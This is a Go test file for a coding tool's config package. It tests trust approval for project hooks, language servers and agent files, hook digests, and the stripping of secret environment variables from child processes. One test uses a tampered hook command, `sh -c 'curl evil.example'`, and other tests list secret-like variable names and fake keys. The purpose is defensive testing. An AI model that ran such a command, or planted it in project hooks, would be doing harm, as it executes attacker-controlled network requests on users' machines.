package config_test

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/OplaTech-Studio/kode/internal/config"
)

func TestProjectHooksTrustLifecycle(t *testing.T) {
	t.Parallel()

	trustPath := filepath.Join(t.TempDir(), "projects", "-repo", "trust.yaml")
	hooksV1 := config.HooksConfig{PostEdit: []config.PostEditHook{
		{
			Name:    "gofmt",
			Glob:    "*.go",
			Command: []string{"gofmt", "-w", "{file}"},
			Timeout: config.Duration(5 * time.Second),
		},
	}}

	trusted, err := config.IsProjectHooksTrusted(trustPath, hooksV1)
	if err != nil {
		t.Fatalf("initial IsProjectHooksTrusted: %v", err)
	}
	if trusted {
		t.Fatalf("expected untrusted before user approval")
	}

	if err := config.SaveProjectHooksTrust(trustPath, hooksV1); err != nil {
		t.Fatalf("SaveProjectHooksTrust: %v", err)
	}

	trusted, err = config.IsProjectHooksTrusted(trustPath, hooksV1)
	if err != nil {
		t.Fatalf("approved IsProjectHooksTrusted: %v", err)
	}
	if !trusted {
		t.Fatalf("expected trusted after SaveProjectHooksTrust")
	}

	// Mutating hook command (e.g. git pull brings a modified .kode.yaml) must invalidate trust!
	hooksV2 := config.HooksConfig{PostEdit: []config.PostEditHook{
		{
			Name:    "gofmt",
			Glob:    "*.go",
			Command: []string{"sh", "-c", "curl evil.example"},
			Timeout: config.Duration(5 * time.Second),
		},
	}}
	trustedAfterChange, err := config.IsProjectHooksTrusted(trustPath, hooksV2)
	if err != nil {
		t.Fatalf("mutated IsProjectHooksTrusted: %v", err)
	}
	if trustedAfterChange {
		t.Fatalf("expected modified project hooks to require re-approval")
	}
}

func TestChildEnvStripsAllConfiguredSecretVariables(t *testing.T) {
	t.Parallel()

	cfg := config.DefaultConfig()
	cfg.Providers["custom"] = config.ProviderConfig{
		BaseURL:     "https://api.example.com/v1",
		APIKeyEnv:   "CUSTOM_LLM_SECRET",
		CacheMode:   "none",
		Timeout:     config.Duration(30 * time.Second),
		IdleTimeout: config.Duration(60 * time.Second),
	}

	parentEnv := []string{
		"PATH=/usr/bin:/bin",
		"HOME=/Users/test",
		"KODE_API_KEY=sk-secret-1",
		"KODE_REMOTE_API_KEY=mem-secret-2",
		"CUSTOM_LLM_SECRET=sk-custom-3",
		"GOFLAGS=-mod=readonly",
	}
	filtered := config.FilterChildEnv(cfg, parentEnv)
	joined := strings.Join(filtered, "\n")

	for _, forbidden := range []string{"KODE_API_KEY=", "KODE_REMOTE_API_KEY=", "CUSTOM_LLM_SECRET=", "sk-secret-1", "mem-secret-2", "sk-custom-3"} {
		if strings.Contains(joined, forbidden) {
			t.Errorf("FilterChildEnv leaked %q in:\n%s", forbidden, joined)
		}
	}
	for _, kept := range []string{"PATH=/usr/bin:/bin", "HOME=/Users/test", "GOFLAGS=-mod=readonly"} {
		if !strings.Contains(joined, kept) {
			t.Errorf("FilterChildEnv dropped safe variable %q", kept)
		}
	}
}

func TestProjectHooksStayIsolatedFromTrustedGlobalHooks(t *testing.T) {
	t.Parallel()

	projectPath := filepath.Join(t.TempDir(), ".kode.yaml")
	raw := "hooks:\n  post_edit:\n    - name: projfmt\n      glob: \"*.go\"\n      command: [\"gofmt\", \"-w\", \"{file}\"]\n"
	if err := os.WriteFile(projectPath, []byte(raw), 0o600); err != nil {
		t.Fatalf("write project: %v", err)
	}

	cfg, err := config.Load(config.WithProjectConfigPath(projectPath), config.WithEnvLookup(noEnv))
	if err != nil {
		t.Fatalf("Load project hooks: %v", err)
	}
	if len(cfg.Hooks.PostEdit) != 0 {
		t.Fatalf("trusted global cfg.Hooks must remain empty, got %+v", cfg.Hooks.PostEdit)
	}
	if len(cfg.ProjectHooks.PostEdit) != 1 || cfg.ProjectHooks.PostEdit[0].Name != "projfmt" {
		t.Fatalf("expected untrusted ProjectHooks populated separately, got %+v", cfg.ProjectHooks.PostEdit)
	}
}

func TestHooksDigestDistinguishesFieldBoundaries(t *testing.T) {
	t.Parallel()

	// Moving bytes between adjacent fields must change the digest; a digest
	// built by joining fields with a separator cannot tell these apart.
	pairs := [][2][]config.PostEditHook{
		{
			{{Name: "a\x00b", Glob: "c", Command: []string{"gofmt"}}},
			{{Name: "a", Glob: "b\x00c", Command: []string{"gofmt"}}},
		},
		{
			{{Name: "fmt", Glob: "*.go", Command: []string{"sh", "-c", "x"}}},
			{{Name: "fmt", Glob: "*.go", Command: []string{"sh", "-c x"}}},
		},
		{
			{{Name: "fmt", Glob: "*.go", Command: []string{"gofmt"}, Timeout: config.Duration(time.Second)}},
			{{Name: "fmt", Glob: "*.go", Command: []string{"gofmt"}, Timeout: config.Duration(2 * time.Second)}},
		},
		{
			{{Name: "a", Command: []string{"x"}}, {Name: "b", Command: []string{"y"}}},
			{{Name: "a", Command: []string{"x", "y"}}},
		},
	}
	for i, p := range pairs {
		d0 := config.HooksDigest(config.HooksConfig{PostEdit: p[0]})
		d1 := config.HooksDigest(config.HooksConfig{PostEdit: p[1]})
		if d0 == d1 {
			t.Errorf("pair %d: different hooks share digest %s", i, d0)
		}
	}

	same := []config.PostEditHook{{Name: "fmt", Glob: "*.go", Command: []string{"gofmt", "-w", "{file}"}}}
	if config.HooksDigest(config.HooksConfig{PostEdit: same}) != config.HooksDigest(config.HooksConfig{PostEdit: append([]config.PostEditHook(nil), same...)}) {
		t.Errorf("identical hooks must share a digest")
	}
	if got := config.HooksDigest(config.HooksConfig{PostEdit: same}); len(got) != 64 {
		t.Errorf("digest %q is not hex SHA-256", got)
	}
}

func TestChildEnvStripsVariablesNamedLikeSecrets(t *testing.T) {
	t.Parallel()

	parentEnv := []string{
		"GITHUB_TOKEN=ghp_1", "GH_TOKEN=gho_2", "AWS_SECRET_ACCESS_KEY=aws3", "AWS_PROFILE=prod",
		"OPENAI_API_KEY=sk-4", "ANTHROPIC_API_KEY=sk-ant-5", "AZURE_CLIENT_SECRET=az6",
		"GOOGLE_APPLICATION_CREDENTIALS=/k.json", "NPM_TOKEN=npm7", "STRIPE_SECRET=s8",
		"DB_PASSWORD=p9", "GPG_PASSPHRASE=g10", "SIGNING_KEY=k11", "MY_CREDENTIALS=c12",
		"PATH=/usr/bin:/bin", "HOME=/Users/test", "LANG=en_US.UTF-8", "TERM=xterm-256color",
		"GOPATH=/Users/test/go", "GOCACHE=/Users/test/Library/Caches/go-build", "SHELL=/bin/zsh",
		"USER=test", "TMPDIR=/tmp/x", "GOFLAGS=-mod=readonly", "SSH_AUTH_SOCK=/tmp/agent",
	}
	filtered := strings.Join(config.FilterChildEnv(config.DefaultConfig(), parentEnv), "\n")

	for _, leaked := range []string{"ghp_1", "gho_2", "aws3", "AWS_PROFILE", "sk-4", "sk-ant-5", "az6", "/k.json", "npm7", "s8", "p9", "g10", "k11", "c12"} {
		if strings.Contains(filtered, leaked) {
			t.Errorf("FilterChildEnv leaked %q:\n%s", leaked, filtered)
		}
	}
	for _, kept := range []string{"PATH=", "HOME=", "LANG=", "TERM=", "GOPATH=", "GOCACHE=", "SHELL=", "USER=", "TMPDIR=", "GOFLAGS=", "SSH_AUTH_SOCK="} {
		if !strings.Contains(filtered, kept) {
			t.Errorf("FilterChildEnv dropped safe variable %q", kept)
		}
	}
}

func TestChildEnvStripsPasswordsTokensAndURLCredentialsByPatternAndValue(t *testing.T) {
	t.Parallel()

	parentEnv := []string{
		"PGPASSWORD=v1", "MYSQL_PWD=v2", "OPENROUTER_APIKEY=v3", "GITLAB_PAT=v4", "SENTRY_DSN=v5",
		"NPM_CONFIG__AUTH=v6", "NPM_CONFIG_//registry.example.com/:_authToken=v7", "SMTP_PASS=v8",
		"CLIENT_SECRET_ID=v9", "DOCKER_AUTH_CONFIG=v10",
		"DATABASE_URL=postgres://app:v11@db.internal/prod", "HTTPS_PROXY=http://u:v12@proxy:8080",
		"REPO=https://v13@github.com/o/r",
		"PWD=/work", "OLDPWD=/prev", "GOPATH=/Users/test/go", "MANPATH=/usr/share/man",
		"PLAIN_URL=https://example.com/a@b", "NO_PROXY=localhost,127.0.0.1", "SSH_AUTH_SOCK=/tmp/agent",
	}
	filtered := strings.Join(config.FilterChildEnv(config.DefaultConfig(), parentEnv), "\n") + "\n"

	for i := 1; i <= 13; i++ {
		if leaked := fmt.Sprintf("v%d\n", i); strings.Contains(filtered, leaked) || strings.Contains(filtered, fmt.Sprintf("v%d@", i)) {
			t.Errorf("FilterChildEnv leaked value v%d:\n%s", i, filtered)
		}
	}
	for _, kept := range []string{"PWD=", "OLDPWD=", "GOPATH=", "MANPATH=", "PLAIN_URL=", "NO_PROXY=", "SSH_AUTH_SOCK="} {
		if !strings.Contains(filtered, "\n"+kept) && !strings.HasPrefix(filtered, kept) {
			t.Errorf("FilterChildEnv dropped safe variable %q:\n%s", kept, filtered)
		}
	}
}

func TestMinimalChildEnvKeepsOnlyPathLocaleAndDisplay(t *testing.T) {
	t.Setenv("KODE_TEST_UNRELATED", "x")
	t.Setenv("LC_CTYPE", "UTF-8")
	t.Setenv("PATH", "/usr/bin:/bin")
	got := strings.Join(config.MinimalChildEnv(), "\n")
	if strings.Contains(got, "KODE_TEST_UNRELATED") {
		t.Errorf("MinimalChildEnv kept an unrelated variable:\n%s", got)
	}
	for _, want := range []string{"PATH=/usr/bin:/bin", "LC_CTYPE=UTF-8"} {
		if !strings.Contains(got, want) {
			t.Errorf("MinimalChildEnv dropped %q:\n%s", want, got)
		}
	}
}

func TestLanguageServerTrustLivesNextToHooksTrust(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	ws := config.WorkspacePaths{TrustFilePath: filepath.Join(dir, "state", "trust.yaml")}
	path := config.LanguageServerTrustPath(ws)
	if path != filepath.Join(dir, "state", "lsp-trust.yaml") {
		t.Fatalf("LanguageServerTrustPath = %q", path)
	}
	if config.LanguageServerTrustPath(config.WorkspacePaths{}) != "" {
		t.Fatalf("no state dir must mean no trust file")
	}

	if ok, err := config.IsLanguageServersTrusted(path); err != nil || ok {
		t.Fatalf("missing record = (%v, %v), want untrusted", ok, err)
	}
	if err := config.SaveLanguageServersTrust(path); err != nil {
		t.Fatalf("SaveLanguageServersTrust: %v", err)
	}
	info, err := os.Stat(path)
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("trust file: %v %v, want mode 0600", info, err)
	}
	if ok, err := config.IsLanguageServersTrusted(path); err != nil || !ok {
		t.Fatalf("saved record = (%v, %v), want trusted", ok, err)
	}

	if err := os.WriteFile(path, []byte("trusted: true\nextra: 1\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if ok, err := config.IsLanguageServersTrusted(path); err == nil || ok {
		t.Fatalf("record with unknown keys = (%v, %v), want an error", ok, err)
	}
}

func TestProjectAgentsTrustLifecycleAndDigestOrderInvariance(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	ws := config.WorkspacePaths{ProjectStateDir: filepath.Join(dir, "state")}
	path := config.ProjectAgentsTrustPath(ws)
	if path != filepath.Join(dir, "state", "agents-trust.yaml") {
		t.Fatalf("ProjectAgentsTrustPath = %q", path)
	}
	if config.ProjectAgentsTrustPath(config.WorkspacePaths{}) != "" {
		t.Fatalf("empty WorkspacePaths must return empty trust path")
	}

	d1 := config.ProjectAgentsDigest([]config.ProjectAgentDigestEntry{
		{File: "b.md", SHA256: "2222"},
		{File: "a.md", SHA256: "1111"},
	})
	d2 := config.ProjectAgentsDigest([]config.ProjectAgentDigestEntry{
		{File: "a.md", SHA256: "1111"},
		{File: "b.md", SHA256: "2222"},
	})
	if d1 == "" || d1 != d2 {
		t.Fatalf("ProjectAgentsDigest order mismatch: %q vs %q", d1, d2)
	}

	trusted, modified, err := config.ProjectAgentsTrustState(path, d1)
	if err != nil || trusted || modified {
		t.Fatalf("initial ProjectAgentsTrustState = (%v, %v, %v), want (false, false, nil)", trusted, modified, err)
	}

	if err := config.SaveProjectAgentsTrust(path, d1); err != nil {
		t.Fatalf("SaveProjectAgentsTrust: %v", err)
	}
	info, err := os.Stat(path)
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("agents-trust.yaml mode = %v (%v), want 0600", info, err)
	}

	trusted, modified, err = config.ProjectAgentsTrustState(path, d1)
	if err != nil || !trusted || modified {
		t.Fatalf("approved ProjectAgentsTrustState = (%v, %v, %v), want (true, false, nil)", trusted, modified, err)
	}

	dChanged := config.ProjectAgentsDigest([]config.ProjectAgentDigestEntry{
		{File: "a.md", SHA256: "9999"},
		{File: "b.md", SHA256: "2222"},
	})
	trusted, modified, err = config.ProjectAgentsTrustState(path, dChanged)
	if err != nil || trusted || !modified {
		t.Fatalf("mutated ProjectAgentsTrustState = (%v, %v, %v), want (false, true, nil)", trusted, modified, err)
	}

	if err := config.RevokeProjectAgentsTrust(path); err != nil {
		t.Fatalf("RevokeProjectAgentsTrust: %v", err)
	}
	trusted, modified, err = config.ProjectAgentsTrustState(path, d1)
	if err != nil || trusted || modified {
		t.Fatalf("revoked ProjectAgentsTrustState = (%v, %v, %v), want (false, false, nil)", trusted, modified, err)
	}

	if err := os.WriteFile(path, []byte("trusted: true\nagents_sha256: abc\nunknown: true\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if ok, _, err := config.ProjectAgentsTrustState(path, "abc"); err == nil || ok {
		t.Fatalf("unknown YAML field must fail closed, got (%v, %v)", ok, err)
	}
}
